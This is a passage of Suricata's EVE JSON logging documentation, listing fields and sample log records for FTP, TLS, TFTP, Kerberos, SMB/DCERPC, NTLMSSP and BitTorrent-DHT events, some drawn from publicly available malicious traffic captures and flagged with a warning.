correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"ftp"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"ftp"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2024-12-04T22:21:03.587281+0100",
     "flow_id": 1708108789399148,
     "pcap_cnt": 23087637,
     "event_type": "ftp",
     "src_ip": "10.12.4.101",
     "src_port": 49771,
     "dest_ip": "192.254.225.136",
     "dest_port": 21,
     "proto": "TCP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "community_id": "1:BcmPrdOmWvmcISXJhO4oD9+qE2I=",
     "ftp": {
       "command": "STOR",
       "command_data": "PW_gary.strickman-DESKTOP-VJCRXEB_2024_12_04_21_20_57.html",
       "command_truncated": false,
       "completion_code": [
         "150",
         "226"
       ],
       "reply": [
         "Accepted data connection",
         "226-File successfully transferred",
         "0.087 seconds (measured here), 4.39 Kbytes per second"
       ],
       "reply_received": "yes",
       "reply_truncated": false
     }
   }

.. raw:: html

   </details>

Event type: FTP_DATA
--------------------

Fields
~~~~~~

* "command": The FTP command associated with the event.
* "filename": The name of the involved file.

Examples
~~~~~~~~

Example of FTP_DATA logging:

::

  "ftp_data": {
    "filename": "temp.txt",
    "command": "RETR"
  }

FTP_DATA JSON log example
~~~~~~~~~~~~~~~~~~~~~~~~~

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"ftp_data"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"ftp_data"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2024-12-04T22:21:03.538340+0100",
     "flow_id": 2088256765611704,
     "parent_id": 1708108789399148,
     "pcap_cnt": 23087636,
     "event_type": "ftp_data",
     "src_ip": "10.12.4.101",
     "src_port": 49772,
     "dest_ip": "192.254.225.136",
     "dest_port": 46489,
     "proto": "TCP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "community_id": "1:X3/3Fw+jlQffnYhr/0CHcKrsIVU=",
     "ftp_data": {
       "filename": "PW_gary.strickman-DESKTOP-VJCRXEB_2024_12_04_21_20_57.html",
       "command": "STOR"
     }
   }

.. raw:: html

   </details>

Event type: TLS
---------------

Fields
~~~~~~

* "subject": The subject field from the TLS certificate
* "issuer": The issuer field from the TLS certificate
* "session_resumed": This field has the value of "true" if the TLS session was resumed via a session id. If this field appears, "subject" and "issuer" do not appear, since a TLS certificate is not seen.

If extended logging is enabled the following fields are also included:

* "serial": The serial number of the TLS certificate
* "fingerprint": The (SHA1) fingerprint of the TLS certificate
* "sni": The Server Name Indication (SNI) extension sent by the client
* "version": The SSL/TLS version used
* "notbefore": The NotBefore field from the TLS certificate
* "notafter": The NotAfter field from the TLS certificate
* "ja3": The JA3 fingerprint consisting of both a JA3 hash and a JA3 string
* "ja3s": The JA3S fingerprint consisting of both a JA3 hash and a JA3 string
* "ja4": The JA4 client fingerprint for TLS
* "client_alpns": array of strings with ALPN values
* "server_alpns": array of strings with ALPN values

JA3 and JA4 must be enabled in the Suricata config file (set 'app-layer.protocols.tls.ja3-fingerprints'/'app-layer.protocols.tls.ja4-fingerprints' to 'yes').

In addition to this, custom logging also allows the following fields:

* "certificate": The TLS certificate base64 encoded
* "chain": The entire TLS certificate chain base64 encoded
* "client_handshake": structure containing "version", "ciphers" ([u16]), "exts" ([u16]), "sig_algs" ([u16]),
  for client hello supported cipher suites, extensions, and signature algorithms,
  respectively, in the order that they're mentioned (ie. unsorted)
* "server_handshake": structure containing "version", "chosen cipher", "exts" ([u16]), for server hello
  in the order that they're mentioned (ie. unsorted)

Examples
~~~~~~~~

Example of regular TLS logging:

::

  "tls": {
      "subject": "C=US, ST=California, L=Mountain View, O=Google Inc, CN=*.google.com",
      "issuerdn": "C=US, O=Google Inc, CN=Google Internet Authority G2"
  }

Example of regular TLS logging for resumed sessions:

::

  "tls": {
      "session_resumed": true
  }

Example of extended TLS logging:

::

  "tls": {
      "subject": "C=US, ST=California, L=Mountain View, O=Google Inc, CN=*.google.com",
      "issuerdn": "C=US, O=Google Inc, CN=Google Internet Authority G2",
      "serial": "0C:00:99:B7:D7:54:C9:F6:77:26:31:7E:BA:EA:7C:1C",
      "fingerprint": "8f:51:12:06:a0:cc:4e:cd:e8:a3:8b:38:f8:87:59:e5:af:95:ca:cd",
      "sni": "calendar.google.com",
      "version": "TLS 1.2",
      "notbefore": "2017-01-04T10:48:43",
      "notafter": "2017-03-29T10:18:00"
  }

Example of certificate logging using TLS custom logging (subject, sni, certificate):

::

  "tls": {
      "subject": "C=US, ST=California, L=Mountain View, O=Google Inc, CN=*.googleapis.com
      "sni": "www.googleapis.com",
      "certificate": "MIIE3TCCA8WgAwIBAgIIQPsvobRZN0gwDQYJKoZIhvcNAQELBQAwSTELMA [...]"
   }

TLS JSON log example
~~~~~~~~~~~~~~~~~~~~

.. warning::

   The example below is taken from real, publicly available malicious
   traffic. Domain names, IP addresses, URLs, file names and other values
   in it may be associated with live malware. Handle with caution and do
   not visit, resolve or download any of them.

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"tls"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"tls"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2020-04-22T00:04:42.359494+0200",
     "flow_id": 603277039109469,
     "pcap_cnt": 9577511,
     "event_type": "tls",
     "src_ip": "10.4.21.103",
     "src_port": 49807,
     "dest_ip": "45.35.72.2",
     "dest_port": 80,
     "proto": "TCP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "community_id": "1:u6FyO1iz57mHKE0dl+nyXeBefiQ=",
     "tls": {
       "subject": "C=DE, O=philandro Software GmbH, CN=AnyNet Relay",
       "issuerdn": "CN=AnyNet Root CA, O=philandro Software GmbH, C=DE",
       "serial": "00:F1:88:30:76:74:53:24:93",
       "fingerprint": "9e:08:d2:58:a9:02:cd:4f:e2:4a:26:b8:48:5c:43:0b:81:29:99:e3",
       "version": "TLS 1.2",
       "notbefore": "2018-11-18T02:14:23",
       "notafter": "2028-11-15T02:14:23",
       "ja3": {
         "hash": "3f2fba0262b1a22b739126dfb2fe7a7d",
         "string": "771,49200-49196-49192-49188-49172-49162-165-163-161-159-107-106-105-104-57-56-55-54-49202-49198-49194-49190-49167-49157-157-61-53-49199-49195-49191-49187-49171-49161-164-162-160-158-103-64-63-62-51-50-49-48-49201-49197-49193-49189-49166-49156-156-60-47-255,11-10-35-13-15,23-25-28-27-24-26-22-14-13-11-12-9-10,0-1-2"
       },
       "ja3s": {
         "hash": "107030a763c7224285717ff1569a17f3",
         "string": "771,49196,11-65281"
       },
       "ja4": "t12i550500_168bb377f8c8_a1e935682795",
       "client": {
         "subject": "CN=AnyDesk Client",
         "issuerdn": "CN=AnyDesk Client",
         "fingerprint": "94:f5:49:e0:54:7d:1c:1b:c4:70:1b:9b:be:fe:6c:aa:64:78:06:32",
         "serial": "01",
         "notbefore": "2020-04-21T22:04:42",
         "notafter": "2070-04-09T22:04:42"
       }
     }
   }

.. raw:: html

   </details>

Event type: TFTP
----------------

Fields
~~~~~~

* "packet": The operation code, can be "read" or "write" or "error"
* "file": The filename transported with the tftp protocol
* "mode": The mode field, can be "octet" or "mail" or "netascii" (or any combination of upper and lower case)

Example of TFTP logging:

::

  "tftp": {
      "packet": "write",
      "file": "rfc1350.txt",
      "mode": "octet"
   }

TFTP JSON log example
~~~~~~~~~~~~~~~~~~~~~

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"tftp"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"tftp"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2024-06-08T00:39:14.996321+0200",
     "flow_id": 619993557285317,
     "pcap_cnt": 21015480,
     "event_type": "tftp",
     "src_ip": "91.92.245.251",
     "src_port": 40407,
     "dest_ip": "203.161.44.208",
     "dest_port": 69,
     "proto": "UDP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "community_id": "1:683LmeE0dxAal3ZQ4Qy1ENmERec=",
     "tftp": {
       "packet": "read",
       "file": "pxelinux.0",
       "mode": "octet"
     }
   }

.. raw:: html

   </details>

Event type: KRB5
----------------

KRB5 Fields
~~~~~~~~~~~

* "cname" (string): The client PrincipalName
* "encryption" (string): Encryption used (only in AS-REP and TGS-REP)
* "error_code" (string): Error code, if request has failed
* "failed_request" (string): The request type for which the response had an error_code
* "msg_type" (string): The message type: AS-REQ, AS-REP, etc...
* "realm" (string): The server Realm
* "sname" (string): The server PrincipalName
* "ticket_encryption" (string): Encryption used for ticket
* "ticket_weak_encryption" (boolean): Whether the encryption used for ticket is a weak cipher
* "weak_encryption" (boolean): Whether the encryption used in AS-REP or TGS-REP is a weak cipher

Examples of KRB5 logging:

Pipe open::

    "krb5": {
      "msg_type": "KRB_TGS_REP",
      "cname": "robin",
      "realm": "CYLERA.LAB",
      "sname": "ldap/dc01",
      "encryption": "aes256-cts-hmac-sha1-96",
      "weak_encryption": false,
      "ticket_encryption": "aes256-cts-hmac-sha1-96",
      "ticket_weak_encryption": false
    }

KRB5 JSON log example
~~~~~~~~~~~~~~~~~~~~~

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"krb5"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"krb5"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2018-06-26T22:24:54.947650+0200",
     "flow_id": 1813439849199317,
     "pcap_cnt": 3573923,
     "event_type": "krb5",
     "src_ip": "172.16.5.195",
     "src_port": 49188,
     "dest_ip": "172.16.5.9",
     "dest_port": 88,
     "proto": "TCP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "community_id": "1:2njTwbZBPJZ/SsvtGODLq2KZTwc=",
     "krb5": {
       "msg_type": "KRB_TGS_REP",
       "cname": "raymundo.snow",
       "realm": "RAPTOR-NAV.COM",
       "sname": "host/snow-patrol-pc.raptor-nav.com",
       "encryption": "aes256-cts-hmac-sha1-96",
       "weak_encryption": false,
       "ticket_encryption": "aes256-cts-hmac-sha1-96",
       "ticket_weak_encryption": false
     }
   }

.. raw:: html

   </details>

Event type: SMB
---------------

SMB Fields
~~~~~~~~~~

* "id" (integer): internal transaction id
* "dialect" (string): the negotiated protocol dialect, or "unknown" if missing
* "command" (string): command name. E.g. SMB2_COMMAND_CREATE or SMB1_COMMAND_WRITE_ANDX
* "status" (string): status string. Can be both NT_STATUS or DOS_ERR and other variants
* "status_code" (string): status code as hex string
* "session_id" (integer): SMB2+ session_id. SMB1 user id.
* "tree_id" (integer): Tree ID
* "filename" (string): filename for CREATE and other commands.
* "disposition" (string): requested disposition. E.g. FILE_OPEN, FILE_CREATE and FILE_OVERWRITE. See https://msdn.microsoft.com/en-us/library/ee442175.aspx#Appendix_A_Target_119
* "access" (string): indication of how the file was opened. "normal" or "delete on close" (field is subject to change)
* "created", "accessed", "modified", "changed" (integer): timestamps in seconds since unix epoch
* "size" (integer): size of the requested file
* "fuid" (string): SMB2+ file GUID. SMB1 FID as hex.
* "share" (string): share name.
* "share_type" (string): FILE, PIPE, PRINT or unknown.
* "client_dialects" (array of strings): list of SMB dialects the client speaks.
* "client_guid" (string): client GUID
* "server_guid" (string): server GUID
* "request.native_os" (string): SMB1 native OS string
* "request.native_lm" (string): SMB1 native Lan Manager string
* "response.native_os" (string): SMB1 native OS string
* "response.native_lm" (string): SMB1 native Lan Manager string

One can restrict which transactions are logged by using the "types" field in the
suricata.yaml file. If this field is not specified, all transactions types are logged.
9 values can be specified with this field as shown below:

Configuration::

    - eve-log:
        enabled: yes
        type: file
        filename: eve.json
        types:
          - smb:
              types: [file, tree_connect, negotiate, dcerpc, create,
                session_setup, ioctl, rename, set_file_path_info, generic]

Examples of SMB logging:

Pipe open::

    "smb": {
      "id": 1,
      "dialect": "unknown",
      "command": "SMB2_COMMAND_CREATE",
      "status": "STATUS_SUCCESS",
      "status_code": "0x0",
      "session_id": 4398046511201,
      "tree_id": 1,
      "filename": "atsvc",
      "disposition": "FILE_OPEN",
      "access": "normal",
      "created": 0,
      "accessed": 0,
      "modified": 0,
      "changed": 0,
      "size": 0,
      "fuid": "0000004d-0000-0000-0005-0000ffffffff"
    }

File/pipe close::

  "smb": {
    "id": 15,
    "dialect": "2.10",
    "command": "SMB2_COMMAND_CLOSE",
    "status": "STATUS_SUCCESS",
    "status_code": "0x0",
    "session_id": 4398046511121,
    "tree_id": 1,
  }

Tree connect (share open)::

  "smb": {
    "id": 3,
    "dialect": "2.10",
    "command": "SMB2_COMMAND_TREE_CONNECT",
    "status": "STATUS_SUCCESS",
    "status_code": "0x0",
    "session_id": 4398046511121,
    "tree_id": 1,
    "share": "\\\\admin-pc\\c$",
    "share_type": "FILE"
  }

Dialect negotiation from SMB1 to SMB2 dialect 2.10::

  "smb": {
    "id": 1,
    "dialect": "2.??",
    "command": "SMB1_COMMAND_NEGOTIATE_PROTOCOL",
    "status": "STATUS_SUCCESS",
    "status_code": "0x0",
    "session_id": 0,
    "tree_id": 0,
    "client_dialects": [
      "PC NETWORK PROGRAM 1.0",
      "LANMAN1.0",
      "Windows for Workgroups 3.1a",
      "LM1.2X002",
      "LANMAN2.1",
      "NT LM 0.12",
      "SMB 2.002",
      "SMB 2.???"
    ],
    "server_guid": "aec6e793-2b11-4019-2d95-55453a0ad2f1"
  }
  "smb": {
    "id": 2,
    "dialect": "2.10",
    "command": "SMB2_COMMAND_NEGOTIATE_PROTOCOL",
    "status": "STATUS_SUCCESS",
    "status_code": "0x0",
    "session_id": 0,
    "tree_id": 0,
    "client_dialects": [
      "2.02",
      "2.10"
    ],
    "client_guid": "601985d2-aad9-11e7-8494-00088bb57f27",
    "server_guid": "aec6e793-2b11-4019-2d95-55453a0ad2f1"
  }

SMB1 partial SMB1_COMMAND_SESSION_SETUP_ANDX::

    "request": {
      "native_os": "Unix",
      "native_lm": "Samba 3.9.0-SVN-build-11572"
    },
    "response": {
      "native_os": "Windows (TM) Code Name \"Longhorn\" Ultimate 5231",
      "native_lm": "Windows (TM) Code Name \"Longhorn\" Ultimate 6.0"
    }

DCERPC fields
~~~~~~~~~~~~~

* "request" (string): command. E.g. REQUEST, BIND.
* "response" (string): reply. E.g. RESPONSE, BINDACK or FAULT.
* "opnum" (integer): the opnum
* "call_id" (integer): the call id
* "frag_cnt" (integer): the number of fragments for the stub data
* "stub_data_size": total stub data size
* "interfaces" (array): list of interfaces
* "interfaces.uuid" (string): string representation of the UUID
* "interfaces.version" (string): interface version
* "interfaces.ack_result" (integer): ack result
* "interfaces.ack_reason" (integer): ack reason
* "interfaces.service" (string): service name for the UUID
* "interfaces.procedure" (string): procedure name for the UUID and opnum


DCERPC REQUEST/RESPONSE::

  "smb": {
    "id": 4,
    "dialect": "unknown",
    "command": "SMB2_COMMAND_IOCTL",
    "status": "STATUS_SUCCESS",
    "status_code": "0x0",
    "session_id": 4398046511201,
    "tree_id": 0,
    "dcerpc": {
      "request": "REQUEST",
      "response": "RESPONSE",
      "opnum": 0,
      "req": {
        "frag_cnt": 1,
        "stub_data_size": 136
      },
      "res": {
        "frag_cnt": 1,
        "stub_data_size": 8
      },
      "call_id": 2
    }
  }

DCERPC BIND/BINDACK::

  "smb": {
    "id": 53,
    "dialect": "2.10",
    "command": "SMB2_COMMAND_WRITE",
    "status": "STATUS_SUCCESS",
    "status_code": "0x0",
    "session_id": 35184439197745,
    "tree_id": 1,
    "dcerpc": {
      "request": "BIND",
      "response": "BINDACK",
      "interfaces": [
        {
          "uuid": "12345778-1234-abcd-ef00-0123456789ac",
          "service": "samr",
          "version": "1.0",
          "ack_result": 2,
          "ack_reason": 0
        },
        {
          "uuid": "12345778-1234-abcd-ef00-0123456789ac",
          "service": "samr",
          "version": "1.0",
          "ack_result": 0,
          "ack_reason": 0
        },
        {
          "uuid": "12345778-1234-abcd-ef00-0123456789ac",
          "service": "samr",
          "version": "1.0",
          "ack_result": 3,
          "ack_reason": 0
        }
      ],
      "call_id": 2
    }

DCERPC JSON log example
~~~~~~~~~~~~~~~~~~~~~~~

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"dcerpc"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"dcerpc"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2023-08-09T18:28:48.342007+0200",
     "flow_id": 14979355229118,
     "pcap_cnt": 20213872,
     "event_type": "dcerpc",
     "src_ip": "10.8.9.95",
     "src_port": 52122,
     "dest_ip": "10.8.9.9",
     "dest_port": 135,
     "proto": "TCP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "metadata": {
       "flowbits": [
         "ET.dcerpc.endians"
       ]
     },
     "community_id": "1:j/f7ZPog1xEFz0GcyZ+rZBy2tIg=",
     "dcerpc": {
       "request": "REQUEST",
       "req": {
         "opnum": 3,
         "frag_cnt": 1,
         "stub_data_size": 144
       },
       "interfaces": [
         {
           "uuid": "e1af8308-5d1f-11c9-91a4-08002b14a0fa",
           "version": "3.0",
           "ack_result": 0,
           "service": "epmapper",
           "procedure": "ept_map"
         }
       ],
       "response": "RESPONSE",
       "res": {
         "frag_cnt": 1,
         "stub_data_size": 252
       },
       "call_id": 2,
       "rpc_version": "5.0"
     }
   }

.. raw:: html

   </details>

NTLMSSP fields
~~~~~~~~~~~~~~

* "domain" (string): the Windows domain.
* "user" (string): the user.
* "host" (string): the host.
* "version" (string): the client version.

Example::

    "ntlmssp": {
      "domain": "VNET3",
      "user": "administrator",
      "host": "BLU",
      "version": "60.230 build 13699 rev 188"
    }

More complete example::

  "smb": {
    "id": 3,
    "dialect": "NT LM 0.12",
    "command": "SMB1_COMMAND_SESSION_SETUP_ANDX",
    "status": "STATUS_SUCCESS",
    "status_code": "0x0",
    "session_id": 2048,
    "tree_id": 0,
    "ntlmssp": {
      "domain": "VNET3",
      "user": "administrator",
      "host": "BLU",
      "version": "60.230 build 13699 rev 188"
    },
    "request": {
      "native_os": "Unix",
      "native_lm": "Samba 3.9.0-SVN-build-11572"
    },
    "response": {
      "native_os": "Windows (TM) Code Name \"Longhorn\" Ultimate 5231",
      "native_lm": "Windows (TM) Code Name \"Longhorn\" Ultimate 6.0"
    }
  }

Kerberos fields
~~~~~~~~~~~~~~~

* "kerberos.realm" (string): the Kerberos Realm.
* "kerberos.snames (array of strings): snames.

Example::

  "smb": {
    "dialect": "2.10",
    "command": "SMB2_COMMAND_SESSION_SETUP",
    "status": "STATUS_SUCCESS",
    "status_code": "0x0",
    "session_id": 35184439197745,
    "tree_id": 0,
    "kerberos": {
      "realm": "CONTOSO.LOCAL",
      "snames": [
        "cifs",
        "DC1.contoso.local"
      ]
    }
  }

SMB JSON log examples
~~~~~~~~~~~~~~~~~~~~~

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"smb"`` for SMB version 1 (dialect ``NT LM 0.12``).
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"smb"</code> (SMBv1) example</summary>

.. code-block:: json

   {
     "timestamp": "2019-07-05T21:26:24.609006+0200",
     "flow_id": 162765787755879,
     "pcap_cnt": 6105288,
     "event_type": "smb",
     "src_ip": "10.7.5.101",
     "src_port": 49380,
     "dest_ip": "10.7.5.5",
     "dest_port": 445,
     "proto": "TCP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "metadata": {
       "flowbits": [
         "ET.smb.binary",
         "ET.smbdcerpc.endians",
         "stamus.scmr.service.ROpenSCManagerW"
       ]
     },
     "community_id": "1:vq5L7DBFTfnw/QmTqzPCD2b/1VA=",
     "tx_id": 60,
     "smb": {
       "id": 61,
       "dialect": "NT LM 0.12",
       "command": "SMB1_COMMAND_WRITE_ANDX",
       "status": "STATUS_SUCCESS",
       "status_code": "0x0",
       "session_id": 2048,
       "tree_id": 2052,
       "dcerpc": {
         "request": "REQUEST",
         "response": "RESPONSE",
         "opnum": 15,
         "req": {
           "frag_cnt": 1,
           "stub_data_size": 80
         },
         "interfaces": [
           {
             "uuid": "367abb81-9844-35f1-ad32-98f038001003",
             "version": "2.0",
             "service": "svcctl",
             "procedure": "OpenSCManagerW"
           }
         ],
         "res": {
           "frag_cnt": 1,
           "stub_data_size": 24
         },
         "call_id": 1
       }
     }
   }

.. raw:: html

   </details>

Here is an example of ``"event_type":"smb"`` for SMB version 2 (dialect ``2.10``).
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"smb"</code> (SMBv2) example</summary>

.. code-block:: json

   {
     "timestamp": "2019-07-02T17:32:51.772529+0200",
     "flow_id": 1028456202396727,
     "pcap_cnt": 6080401,
     "event_type": "smb",
     "src_ip": "10.7.2.101",
     "src_port": 49769,
     "dest_ip": "10.7.2.2",
     "dest_port": 445,
     "proto": "TCP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "metadata": {
       "flowbits": [
         "ET.smbdcerpc.endians"
       ]
     },
     "community_id": "1:DrC04N1ixXltaaL3+g6f1lR9vHU=",
     "tx_id": 6,
     "smb": {
       "id": 7,
       "dialect": "2.10",
       "command": "SMB2_COMMAND_IOCTL",
       "status": "STATUS_SUCCESS",
       "status_code": "0x0",
       "session_id": 4398046511153,
       "tree_id": 1,
       "dcerpc": {
         "request": "REQUEST",
         "response": "RESPONSE",
         "opnum": 64,
         "req": {
           "frag_cnt": 1,
           "stub_data_size": 124
         },
         "interfaces": [
           {
             "uuid": "12345778-1234-abcd-ef00-0123456789ac",
             "version": "1.0",
             "service": "samr",
             "procedure": "SamrConnect5"
           }
         ],
         "res": {
           "frag_cnt": 1,
           "stub_data_size": 40
         },
         "call_id": 2
       }
     }
   }

.. raw:: html

   </details>

Here is an example of ``"event_type":"smb"`` for SMB version 3 (dialect ``3.11``).
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"smb"</code> (SMBv3) example</summary>

.. code-block:: json

   {
     "timestamp": "2021-03-02T18:28:02.823840+0100",
     "flow_id": 641709275032358,
     "pcap_cnt": 11428609,
     "event_type": "smb",
     "src_ip": "10.3.2.101",
     "src_port": 49705,
     "dest_ip": "10.3.2.1",
     "dest_port": 445,
     "proto": "TCP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "community_id": "1:cXhDSaBX3QpUFu38K5GCd77V3C8=",
     "tx_id": 1,
     "smb": {
       "id": 2,
       "dialect": "3.11",
       "command": "SMB2_COMMAND_NEGOTIATE_PROTOCOL",
       "status": "STATUS_SUCCESS",
       "status_code": "0x0",
       "session_id": 0,
       "tree_id": 0,
       "client_dialects": [
         "2.02",
         "2.10",
         "3.00",
         "3.02",
         "3.11"
       ],
       "client_guid": "8f4ef926-7b7c-11eb-3caa-0800ae471c02",
       "server_guid": "84c95b0b-1f56-459a-5d90-562623dcd775",
       "max_read_size": 8388608,
       "max_write_size": 8388608
     }
   }

.. raw:: html

   </details>


Event type: BITTORRENT-DHT
--------------------------

Common fields:
~~~~~~~~~~~~~~

* "transaction_id" (hex): the unique id of the transaction, generated by node making the request (a.k.a the querying node). Same transaction_id is echoed back by responding nodes.
* "client_version" (hex): identifies the type and version of the bittorrent-dht client. Some implementations may be missing this field.

Extra fields:
~~~~~~~~~~~~~
Packets should also contain one of either the fields:

| error

* "error": details of an error which occurred while processing the request
   * "error.num" (num): the error code
   * "error.msg" (string): the error message

| request_type and request

* "request_type" (string): the type of the request (a.k.a. the query). Included if this packet was a request
* "request": a request (a.k.a. a query) sent by the bittorrent-dht client
   * "request.id" (hex): the node ID of the node which sent the request (20 bytes in network byte order)
   * "request.target" (hex): the target node ID. Used by the find_node request_type
   * "request.info_hash" (hex): info hash of target torrent (20 bytes). Used by the get_peers and announce_peer request_types
   * "request.token" (hex): token key received from previous get_peers request. Used by the announce_peer request type
   * "request.implied_port" (num): 0 or 1, if 1 ignore provided port and use source port of UDP packet. Used by the announce_peer request_type
   * "request.port" (num): port on which peer will download torrent. Used by the announce_peer request_type

| response

* "response": a response to the client's request
   * "response.id" (hex): the node ID of the node which sent the response (20 bytes in network byte order)
   * "response.nodes" (array): find_node/get_peers - a list of info objects for target node or K(8) closest good nodes in routing table
   * "response.nodes6" (array): find_node/get_peers - a list of info objects for target node or K(8) closest good nodes in routing table (ipv6)
   * "response.values" (array): list of compact peer info strings. Used by the get_peers request_type
   * "response.token" (hex): token key required for sender's future announce_peer query

| node object

* "id" (hex): node ID
* "ip" (string): IPv4 or IPv6 address of node
* "port" (integer): node port

| peer object (values array)

* "ip" (string): IPv6 or IPv6 address of node
* "port" (integer): node port

Examples:
~~~~~~~~~

Ping and response::

  "bittorrent_dht": {
    "transaction_id": "0c17",
    "client_version": "4c540126",
    "request_type": "ping",
    "request": {
      "id": "41aff1580119f074e2f537f231f12adf684f0d1f"
    }
  }

  "bittorrent_dht": {
    "transaction_id": "0c17",
    "client_version": "5554b50c",
    "response": {
      "id": "42aeb304a0845b3b9ee089327b48967b8e87b2e2"
    }
  }

Find_node and response::

  "bittorrent_dht": {
    "transaction_id": "420f0000",
    "client_version": "5554b50c",
    "request_type": "find_node",
    "request": {
      "id": "37579bad1bad166af4329508096fae8c553c6cf4",
      "target": "37579bad1bad166af4329508096fae8c553c6cf4"
    }
  }

Get_peers and response with values param::

  "bittorrent_dht": {
    "transaction_id": "05e4",
    "client_version": "4c540126",
    "request_type": "get_peers",
    "request": {
      "id": "41aff1580119f074e2f537f231f12adf684f0d1f",
      "info_hash": "19a6fcfcba6cc2c6d371eb754074d095adb5d291"
    }
  }
  "bittorrent_dht": {
    "transaction_id": "05e4",
    "client_version": "555462d6",
    "response": {
      "id": "19a6f98be177e32e7b5bd77276d529f03e3ba8a9",
      "values": [
        {
          "ip": "45.238.190.2",
          "port": 6881
        },
        {
          "ip": "185.70.52.245",
          "port": 51215
        },
        {
          "ip": "45.21.238.247",
          "port": 55909
        },
        {
          "ip": "62.28.248.195",
          "port": 6881
        }
      ],
      "token": "c17094641ca8844d711120baecb2b5cf25435614"
    }
  }

Get_peers and response with nodes param::

   "bittorrent_dht": {
    "transaction_id": "44e6",
    "client_version": "4c540126",
    "request_type": "get_peers",
    "request": {
      "id": "41aff1580119f074e2f537f231f12adf684f0d1f",
      "info_hash": "19a6fcfcba6cc2c6d371eb754074d095adb5d291"
    }
  }

  "bittorrent_dht": {
    "transaction_id": "44e6",
    "response": {
      "id": "19a7c8f4f6d14d9f87a67671720633e551f30cb7",
      "values": [
        {
          "ip": "45.22.252.153",
          "port": 36798
        },
        {
          "ip": "94.41.206.37",
          "port": 30850
        },
        {
          "ip": "84.228.120.50",
          "port": 6881
        },
        {
          "ip": "178.81.206.84",
          "port": 12373
        },
        {
          "ip": "110.188.93.186",
          "port": 22223
        }
      ],
      "token": "c897ee539e02a54595b4d7cfb6319ad48e71b282"
    }
  }

Announce_peer and response::

  "bittorrent_dht": {
    "transaction_id": "aa",
    "request_type": "announce_peer",
    "request": {
      "id": "abcdefghij0123456789",
      "info_hash": "mnopqrstuvwxyz123456",
      "token": "aoeusnth",
      "port": 6881
    }
  }
  "bittorrent_dht": {
    "transaction_id": "aa",
    "response": {
      "id": "mnopqrstuvwxyz123456"
    }
  }

Announce_peer with implied_port param and response::

  "bittorrent_dht": {
    "transaction_id": "7fe9",
    "client_version": "4c540126",
    "request_type": "announce_peer",
    "request": {
      "id": "51bc83f53417a62a40e8a48170cad369a13fef3c",
      "info_hash": "19a6fcfcba6cc2c6d371eb754074d095adb5d291",
      "token": "cacbef35",
      "implied_port": 1,
      "port": 54892
    }
  }

  "bittorrent_dht": {
    "transaction_id": "7fe9",
    "client_version": "4c54012f",
    "response": {
      "id": "19a66dece45e0288ab75d141e0255738a1ce8508"
    }
  }

Sample error responses::

  "bittorrent_dht": {
    "transaction_id": "aa",
    "error": {
      "num": 201,
      "msg": "A Generic Error Ocurred"
    }
  }
  "bittorrent_dht": {
    "transaction_id": "aa",
    "error": {
      "num": 203,
      "msg": "Malformed Packet"
    }
  }

BITTORRENT-DHT JSON log example
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"bittorrent_dht"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"bittorrent_dht"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2024-09-07T22:22:57.037533+0200",
     "flow_id": 442679820639288,
     "pcap_cnt": 22552996,
     "event_type": "bittorrent_dht",
     "src_ip": "47.84.92.13",
     "src_port": 57957,
     "dest_ip": "203.161.44.208",
